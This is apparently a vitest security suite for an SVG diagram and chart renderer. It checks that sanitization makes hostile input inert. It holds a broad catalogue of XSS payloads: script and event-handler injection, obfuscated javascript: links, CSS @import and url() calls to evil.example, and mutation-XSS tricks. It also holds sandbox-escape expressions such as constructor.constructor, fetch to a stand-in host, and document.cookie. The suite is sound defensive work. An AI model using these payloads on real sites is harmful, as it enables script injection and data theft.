// SPDX-License-Identifier: MIT
// @vitest-environment jsdom
// Hostile input, end to end. A fence is document text, and a document can
// come from anyone: whatever a fence says, what reaches the page is inert, or
// the fence is refused and stays a code block.
import { afterEach, beforeAll, beforeEach, describe, expect, it, vi } from "vitest";
import { chartConfig, vegaLiteRenderer } from "../src/chart.js";
import { checkChartSource } from "../src/chart-policy.js";
import { drawChart } from "../src/chart-render.js";
import { hydrateDiagrams } from "../src/hydrate.js";
import { clearDiagramCache, renderDiagram, standaloneDiagramSvg } from "../src/render.js";
import { sanitizeDiagramCss, sanitizeDiagramSvg } from "../src/sanitize-svg.js";
import { configureDiagrams } from "../src/settings.js";
import { LIGHT, stubSvgLayout } from "./helpers.js";

const ROOT = "mica-diagram-66";
const SVG_NS = "http://www.w3.org/2000/svg";

function svg(inner: string, attrs = ""): string {
  return `<svg xmlns="${SVG_NS}" xmlns:xlink="http://www.w3.org/1999/xlink" id="${ROOT}" width="100" height="50" ${attrs}>${inner}</svg>`;
}

/** Every way a sanitized drawing could still do something, checked node by node and on its serialized form. */
function expectInert(root: Element): void {
  for (const el of [root, ...Array.from(root.querySelectorAll("*"))]) {
    expect(el.namespaceURI, `<${el.localName}> is not SVG`).toBe(SVG_NS);
    expect(["script", "foreignObject", "foreignobject", "a", "image", "feImage", "use", "iframe", "animate", "animateMotion", "animateTransform", "set", "object", "embed", "img", "link", "meta", "base", "form", "input", "video", "audio"]).not.toContain(el.localName);
    for (const attr of Array.from(el.attributes)) {
      const name = attr.name.toLowerCase();
      const value = attr.value.toLowerCase();
      expect(name.startsWith("on"), `${el.localName} keeps ${attr.name}`).toBe(false);
      expect(name).not.toBe("xml:base");
      expect(name).not.toBe("srcdoc");
      expect(name).not.toBe("src");
      expect(value, `${el.localName} ${attr.name}`).not.toMatch(/javascript:|vbscript:|data:|https?:|\/\/|expression\(|@import|\\/);
      if (name === "href" || name === "xlink:href") expect(attr.value).toMatch(/^#[A-Za-z_][\w.:-]*$/);
      if (value.includes("url(")) expect(value).toMatch(/^[^(]*url\(["']?#[^)]*\)[^(]*$/);
    }
    if (el.localName === "style") {
      const css = el.textContent ?? "";
      expect(css).not.toMatch(/@|\\|url\(\s*["']?[^#"'\s]|image-set|javascript:|expression\(/i);
      for (const rule of css.split("\n").filter(Boolean)) expect(rule.startsWith(`#${ROOT}`)).toBe(true);
    }
  }
  // The markup itself, with the text of labels set aside: a label may say anything, as text.
  const bare = root.cloneNode(true) as Element;
  const walker = document.createTreeWalker(bare, NodeFilter.SHOW_TEXT);
  for (let node = walker.nextNode(); node; node = walker.nextNode()) {
    if (node.parentElement?.localName !== "style") node.nodeValue = "";
  }
  const serialized = new XMLSerializer().serializeToString(bare);
  expect(serialized).not.toMatch(/<script|<foreignObject|<iframe|<img|<image|<use|\son[a-z]+\s*=|javascript:|evil\.example|__pwned/i);
}

const pwned = () => (globalThis as unknown as { __pwned?: unknown }).__pwned;

beforeAll(stubSvgLayout);
beforeEach(() => {
  clearDiagramCache();
  delete (globalThis as unknown as { __pwned?: unknown }).__pwned;
});
afterEach(() => {
  document.body.innerHTML = "";
  configureDiagrams({ font: null, chartWorker: null });
  vi.restoreAllMocks();
});

describe("hostile SVG from a renderer", () => {
  const CASES: Array<[string, string]> = [
    ["a script element", svg("<script>globalThis.__pwned = 1</script><script href='https://evil.example/x.js'/><rect width='1' height='1'/>")],
    ["a script with an xlink reference", svg('<script xlink:href="https://evil.example/x.js"></script><rect width="1" height="1"/>')],
    ["event handlers on the root and on shapes", svg('<rect width="1" height="1" onclick="globalThis.__pwned=1" onmouseover="globalThis.__pwned=1" ONLOAD="globalThis.__pwned=1"/><g onfocusin="globalThis.__pwned=1" tabindex="0"/>', 'onload="globalThis.__pwned=1" onerror="globalThis.__pwned=1"')],
    ["a javascript: link", svg('<a href="javascript:globalThis.__pwned=1"><text>go</text></a><a xlink:href="JaVaScRiPt:globalThis.__pwned=1"><text>go</text></a>')],
    ["a javascript: link hidden by white space and entities", svg('<a href=" &#x6A;avascript&#58;globalThis.__pwned=1"><text>x</text></a><a href="java&#9;script:globalThis.__pwned=1"><text>y</text></a>')],
    ["a data: link and a data: href on a kept element", svg('<a href="data:text/html,&lt;script&gt;globalThis.__pwned=1&lt;/script&gt;"><text>x</text></a><linearGradient id="g" href="data:image/svg+xml,&lt;svg/&gt;"/>')],
    ["foreignObject with HTML", svg('<foreignObject width="100" height="50"><body xmlns="http://www.w3.org/1999/xhtml"><iframe src="https://evil.example/"></iframe><img src="x" onerror="globalThis.__pwned=1"><form action="https://evil.example/"><input name="q"></form></body></foreignObject>')],
    ["an external use reference", svg('<use href="https://evil.example/sprite.svg#icon"/><use xlink:href="//evil.example/sprite.svg#icon"/><use href="data:image/svg+xml,&lt;svg id=\'x\' onload=\'globalThis.__pwned=1\'/&gt;#x"/>')],
    ["an external image and a filter image", svg('<image href="https://evil.example/pixel.png" width="1" height="1"/><image xlink:href="data:image/svg+xml,&lt;svg onload=\'globalThis.__pwned=1\'/&gt;"/><filter id="f"><feImage href="https://evil.example/f.png"/></filter>')],
    ["a url() in presentation attributes", svg('<rect width="1" height="1" fill="url(https://evil.example/fill)" stroke="url(//evil.example/s)" filter="url(\'https://evil.example/f#x\')" mask="url(data:image/svg+xml,x)" clip-path="URL( https://evil.example/c )"/>')],
    ["a url() and an expression in inline styles", svg('<rect width="1" height="1" style="fill:url(https://evil.example/a)"/><rect width="1" height="1" style="background:url(\'//evil.example/b\')"/><rect width="1" height="1" style="width:expression(globalThis.__pwned=1)"/><rect width="1" height="1" style="-moz-binding:url(https://evil.example/x.xml#y)"/><rect width="1" height="1" style="fill:\\75\\72\\6c(https://evil.example/c)"/>')],
    ["a style sheet with @import, @font-face and url()", svg(`<style>@import url(https://evil.example/a.css); @import "//evil.example/b.css"; @font-face { font-family: x; src: url(https://evil.example/f.woff2); } #${ROOT} rect { fill: url(https://evil.example/p.png); } #${ROOT} circle { background: image-set("https://evil.example/i.png" 1x); } #${ROOT} g { cursor: url(https://evil.example/c.cur), auto; } body { display: none !important; } * { visibility: hidden; } #${ROOT} text { fill: red; }</style><rect width="1" height="1"/><text>kept</text>`)],
    ["a style sheet that tries to break out of its element", svg(`<style>#${ROOT} { fill: red } </style><script>globalThis.__pwned=1</script><style> body { display: none }</style><rect width="1" height="1"/>`)],
    ["a style sheet inside CDATA and a comment", svg(`<style><![CDATA[ body { display:none } @import url(https://evil.example/x.css); ]]></style><style><!-- html { display:none } --></style><rect width="1" height="1"/>`)],
    ["animation that would set a script link or a handler", svg('<a id="l"><text>x</text></a><animate href="#l" attributeName="href" values="javascript:globalThis.__pwned=1"/><set attributeName="onclick" to="globalThis.__pwned=1"/><animateTransform attributeName="transform" type="rotate" from="0" to="360" dur="1s" repeatCount="indefinite"/>')],
    ["an xml:base that would re-root fragment references", svg('<g xml:base="https://evil.example/"><linearGradient id="g" href="#x"/></g>')],
    ["HTML smuggled in as text that changes parsing mode", svg('<title><style></title><img src=x onerror="globalThis.__pwned=1"></style></title><desc><![CDATA[</desc><script>globalThis.__pwned=1</script>]]></desc><text>t</text>')],
    ["elements from another namespace", svg('<math xmlns="http://www.w3.org/1998/Math/MathML"><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=globalThis.__pwned=1&gt;"></mglyph></table></mtext></math><text>t</text>')],
    ["a nested svg, a switch and a textPath", svg('<svg onload="globalThis.__pwned=1"><script>globalThis.__pwned=1</script></svg><switch><foreignObject><b>x</b></foreignObject></switch><text><textPath href="https://evil.example/p.svg#p">x</textPath></text>')],
    ["odd attribute names and class tokens", svg('<g class="ok &quot;&gt;&lt;script&gt; x:y" data-x="1" data-="2" aria-label="fine" formaction="javascript:globalThis.__pwned=1" srcdoc="&lt;script&gt;globalThis.__pwned=1&lt;/script&gt;"><rect width="1" height="1"/></g>')],
  ];

  it.each(CASES)("%s", (_name, markup) => {
    const result = sanitizeDiagramSvg(markup, ROOT);
    // Either nothing safe was left, or what is left is inert.
    if (result) {
      expectInert(result.svg);
      document.body.appendChild(result.svg);
    }
    expect(pwned()).toBeUndefined();
    expect(document.querySelector("script, iframe, img, a, form")).toBeNull();
  });

  it("refuses markup whose root is not an svg element, however it is dressed", () => {
    for (const markup of [
      "<script>globalThis.__pwned=1</script>",
      '<img src=x onerror="globalThis.__pwned=1">',
      `<div><svg xmlns="${SVG_NS}" width="1" height="1"/></div>`,
      '<svg xmlns="http://www.w3.org/1999/xhtml" width="1" height="1"></svg><p>x</p>',
      "",
      "plain text",
    ]) {
      const result = sanitizeDiagramSvg(markup, ROOT);
      if (result) expectInert(result.svg);
      else expect(result).toBeNull();
    }
    expect(sanitizeDiagramSvg("<script>globalThis.__pwned=1</script>", ROOT)).toBeNull();
    expect(sanitizeDiagramSvg('<img src=x onerror="globalThis.__pwned=1">', ROOT)).toBeNull();
    expect(pwned()).toBeUndefined();
  });

  it("refuses a root id that is not a plain word, so no selector can be built from it", () => {
    expect(sanitizeDiagramCss("#x, body { display: none }", "x, body")).toBe("");
    expect(sanitizeDiagramCss("* { display: none }", "*")).toBe("");
  });

  it("stays inert all the way into a page: through renderDiagram, hydration and a standalone copy", async () => {
    const hostile = CASES.map(([, markup]) => markup.replace(/^<svg[^>]*>|<\/svg>$/g, "")).join("");
    const mermaid = await import("../src/mermaid.js");
    vi.spyOn(mermaid.mermaidRenderer, "renderSvg").mockImplementation(async (_source, _theme, id) =>
      svg(hostile).replaceAll(ROOT, id),
    );
    const root = document.createElement("div");
    root.innerHTML = '<pre data-diagram="mermaid"><code>flowchart LR\n  A --&gt; B</code></pre>';
    document.body.appendChild(root);
    await hydrateDiagrams(root, { theme: LIGHT });
    const pre = root.querySelector("pre")!;
    expect(pre.dataset.diagramState).toBe("rendered");
    expect(document.querySelector("script, iframe, img, form, foreignObject, image, use")).toBeNull();
    for (const el of Array.from(pre.querySelectorAll(".diagram-view *"))) {
      for (const attr of Array.from(el.attributes)) expect(attr.name.toLowerCase().startsWith("on")).toBe(false);
    }
    expect(pre.querySelector(".diagram-view")!.innerHTML).not.toMatch(/javascript:|evil\.example|@import/);
    const result = await renderDiagram("mermaid", "flowchart LR\n  A --> B", LIGHT);
    if (!result.ok) throw new Error("expected a drawing");
    const standalone = await standaloneDiagramSvg(result);
    expect(standalone).not.toMatch(/<script|javascript:|evil\.example|@import|\son[a-z]+=/i);
    expect(pwned()).toBeUndefined();
  });
});

describe("hostile diagram sources, through the real library", () => {
  const SOURCES: Array<[string, string]> = [
    ["markup in node labels", 'flowchart LR\n  A["<img src=x onerror=globalThis.__pwned=1>"] --> B["<script>globalThis.__pwned=1</script>"]\n  B --> C["<iframe src=https://evil.example/></iframe>"]'],
    ["script links and callbacks", 'flowchart LR\n  A --> B\n  click A href "javascript:globalThis.__pwned=1" "tip"\n  click B call globalThis.__pwned()'],
    ["an outside link on a node", 'flowchart LR\n  A --> B\n  click A href "https://evil.example/landing" _blank'],
    ["a directive that asks for loose security and HTML labels", '%%{init: {"securityLevel": "loose", "htmlLabels": true, "flowchart": {"htmlLabels": true}}}%%\nflowchart LR\n  A["<b onmouseover=globalThis.__pwned=1>x</b>"] --> B'],
    ["a directive that injects CSS through a theme value", '%%{init: {"themeVariables": {"fontFamily": "x} body { display: none } @import url(https://evil.example/a.css); .y {", "primaryColor": "url(https://evil.example/c)"}}}%%\nflowchart LR\n  A --> B'],
    ["a directive that sets its own CSS", '%%{init: {"themeCSS": "body { display: none } * { background: url(https://evil.example/t) }"}}%%\nflowchart LR\n  A --> B'],
    ["markup in a sequence diagram's messages and notes", 'sequenceDiagram\n  Alice->>Bob: <script>globalThis.__pwned=1</script>\n  Note over Alice,Bob: <img src=x onerror=globalThis.__pwned=1>\n  link Alice: Home @ javascript:globalThis.__pwned=1'],
    ["markup in a class diagram and its links", 'classDiagram\n  class Shape["<svg onload=globalThis.__pwned=1>"]\n  link Shape "javascript:globalThis.__pwned=1" "tip"\n  click Shape href "https://evil.example/"'],
    ["markup in a pie chart's title and slices", 'pie title <script>globalThis.__pwned=1</script>\n  "<img src=x onerror=globalThis.__pwned=1>" : 40\n  "b" : 60'],
  ];

  it.each(SOURCES)("%s", async (_name, source) => {
    const result = await renderDiagram("mermaid", source, LIGHT);
    // A source the library refuses stays a code block; one it draws is inert.
    if (result.ok) {
      for (const el of [result.svg, ...Array.from(result.svg.querySelectorAll("*"))]) {
        expect(el.namespaceURI).toBe(SVG_NS);
        expect(["script", "a", "foreignObject", "image", "use", "iframe", "img"]).not.toContain(el.localName);
        for (const attr of Array.from(el.attributes)) {
          expect(attr.name.toLowerCase().startsWith("on")).toBe(false);
          expect(attr.value).not.toMatch(/javascript:|evil\.example/i);
        }
      }
      const css = Array.from(result.svg.querySelectorAll("style")).map((style) => style.textContent ?? "").join("\n");
      expect(css).not.toMatch(/@import|evil\.example|url\(\s*["']?[^#"'\s)]/);
      for (const rule of css.split("\n").filter(Boolean)) expect(rule.startsWith(`#${result.svg.id}`)).toBe(true);
      document.body.appendChild(result.svg);
    } else {
      expect(typeof result.message).toBe("string");
    }
    expect(document.querySelector("script, iframe, img, a[href]")).toBeNull();
    expect(pwned()).toBeUndefined();
  });
});

describe("hostile chart specs", () => {
  const REFUSED: Array<[string, unknown, string]> = [
    ["a data URL", { data: { url: "data:text/csv,a%0A1" }, mark: "bar" }, "url"],
    ["a remote data URL", { data: { url: "https://evil.example/data.csv" }, mark: "bar" }, "url"],
    ["a URL in a layer's data", { layer: [{ data: { url: "//evil.example/d.json" }, mark: "line" }] }, "url"],
    ["a URL in a lookup transform", { data: { values: [{ a: 1 }] }, transform: [{ lookup: "a", from: { data: { url: "https://evil.example/l.csv" }, key: "a", fields: ["b"] } }], mark: "bar" }, "url"],
    ["a URL encoding channel", { data: { values: [{ a: "https://evil.example/i.png" }] }, mark: "point", encoding: { url: { field: "a" } } }, "url"],
    ["an image mark", { data: { values: [{ img: "https://evil.example/pixel.png" }] }, mark: "image", encoding: { url: { field: "img" } } }, "image_mark"],
    ["an image mark given as an object", { data: { values: [{ a: 1 }] }, mark: { type: "image", width: 20 } }, "image_mark"],
    ["an image mark in a layer", { data: { values: [{ a: 1 }] }, layer: [{ mark: "bar" }, { mark: { type: "image" } }] }, "image_mark"],
    ["a link channel", { data: { values: [{ a: 1, u: "javascript:alert(1)" }] }, mark: "point", encoding: { href: { field: "u" } } }, "href_channel"],
    ["a bound input", { data: { values: [{ a: 1 }] }, params: [{ name: "p", value: 1, bind: { input: "range" } }], mark: "bar" }, "bind"],
    ["a sequence with no end", { data: { sequence: { start: 0, stop: 1e12 } }, mark: "point" }, "sequence_too_long"],
    ["a canvas too large to draw", { data: { values: [{ a: 1 }] }, mark: "bar", width: 1e7 }, "too_wide"],
  ];

  it.each(REFUSED)("refuses %s before anything is compiled", async (_name, spec, code) => {
    const source = JSON.stringify(spec);
    const checked = checkChartSource(source);
    expect(checked.ok).toBe(false);
    if (!checked.ok) expect(checked.violation.code).toBe(code);
    const startWorker = vi.fn(() => {
      throw new Error("no worker should be made");
    });
    configureDiagrams({ chartWorker: startWorker });
    await expect(vegaLiteRenderer.renderSvg(source, LIGHT, "x")).rejects.toMatchObject({ name: "DiagramSyntaxError" });
    const result = await renderDiagram("vega-lite", source, LIGHT, { width: 600 });
    expect(result).toMatchObject({ ok: false, lang: "vega-lite" });
    if (!result.ok && !checked.ok) expect(result.message).toBe(checked.violation.message);
    expect(startWorker).not.toHaveBeenCalled();
  });

  it("says why without repeating anything the spec said", () => {
    for (const [, spec] of REFUSED) {
      const checked = checkChartSource(JSON.stringify(spec));
      if (!checked.ok) expect(checked.violation.message).not.toMatch(/evil\.example|javascript:|data:text/);
    }
  });

  // An expression is run by an interpreter over its parsed tree. It has no
  // way to name a global, reach a constructor or build a function, so each
  // of these either fails to compile or computes a harmless value.
  const EXPRESSIONS = [
    "globalThis.__pwned = 1",
    "window.__pwned = 1",
    "self.__pwned = 1",
    "this.__pwned = 1",
    "(function(){ globalThis.__pwned = 1 })()",
    "datum.constructor.constructor('globalThis.__pwned = 1')()",
    "datum['constructor']['constructor']('globalThis.__pwned = 1')()",
    "datum.a.constructor.constructor('return globalThis')().__pwned = 1",
    "toString.constructor('globalThis.__pwned = 1')()",
    "[].constructor.constructor('globalThis.__pwned = 1')()",
    "datum.__proto__.polluted = 1",
    "datum['__proto__']['polluted'] = 1",
    "eval('globalThis.__pwned = 1')",
    "Function('globalThis.__pwned = 1')()",
    "fetch('https://evil.example/steal')",
    "document.cookie",
    "process.env",
    "require('child_process')",
    "import('https://evil.example/x.js')",
    "setTimeout('globalThis.__pwned = 1', 0)",
  ];

  it.each(EXPRESSIONS)("an expression reaching for globals does nothing: %s", async (expression) => {
    const fetchSpy = vi.fn(async () => new Response("a\n1"));
    vi.stubGlobal("fetch", fetchSpy);
    const specs = [
      { data: { values: [{ a: 1 }, { a: 2 }] }, transform: [{ calculate: expression, as: "x" }], mark: "point", encoding: { x: { field: "a", type: "quantitative" }, y: { field: "x", type: "nominal" } } },
      { data: { values: [{ a: 1 }, { a: 2 }] }, transform: [{ filter: expression }], mark: "point", encoding: { x: { field: "a", type: "quantitative" } } },
      { data: { values: [{ a: 1 }] }, params: [{ name: "p", expr: expression }], mark: "point", encoding: { x: { field: "a", type: "quantitative" } } },
    ];
    for (const spec of specs) {
      // The policy has nothing against an expression; the interpreter is what holds it.
      expect(checkChartSource(JSON.stringify(spec)).ok).toBe(true);
      let drawn: { svg: string } | null = null;
      try {
        drawn = await drawChart(spec, chartConfig(LIGHT));
      } catch (error) {
        expect(error).toBeInstanceOf(Error);
      }
      if (drawn) {
        const clean = sanitizeDiagramSvg(drawn.svg, ROOT);
        if (clean) expectInert(clean.svg);
      }
    }
    await new Promise((resolve) => setTimeout(resolve, 5));
    expect(pwned()).toBeUndefined();
    expect(({} as { polluted?: unknown }).polluted).toBeUndefined();
    expect(fetchSpy).not.toHaveBeenCalled();
    vi.unstubAllGlobals();
  });

  it("hostile text in a chart's title, labels and data is drawn as text", async () => {
    const hostile = '<script>globalThis.__pwned=1</script><img src=x onerror="globalThis.__pwned=1">';
    const field = "<script>globalThis.__pwned=1</script>";
    const spec = {
      title: hostile,
      description: hostile,
      data: { values: [{ [field]: hostile, n: 1 }] },
      mark: { type: "text", tooltip: true },
      encoding: { text: { field, type: "nominal" }, y: { field, type: "nominal", title: hostile }, x: { field: "n", type: "quantitative" } },
    };
    expect(checkChartSource(JSON.stringify(spec)).ok).toBe(true);
    const drawn = await drawChart(spec, chartConfig(LIGHT));
    const clean = sanitizeDiagramSvg(drawn.svg, ROOT)!;
    expect(clean).not.toBeNull();
    expectInert(clean.svg);
    expect(clean.svg.textContent).toContain("<script>");
    document.body.appendChild(clean.svg);
    expect(document.querySelector("script, img")).toBeNull();
    expect(pwned()).toBeUndefined();
  });
});
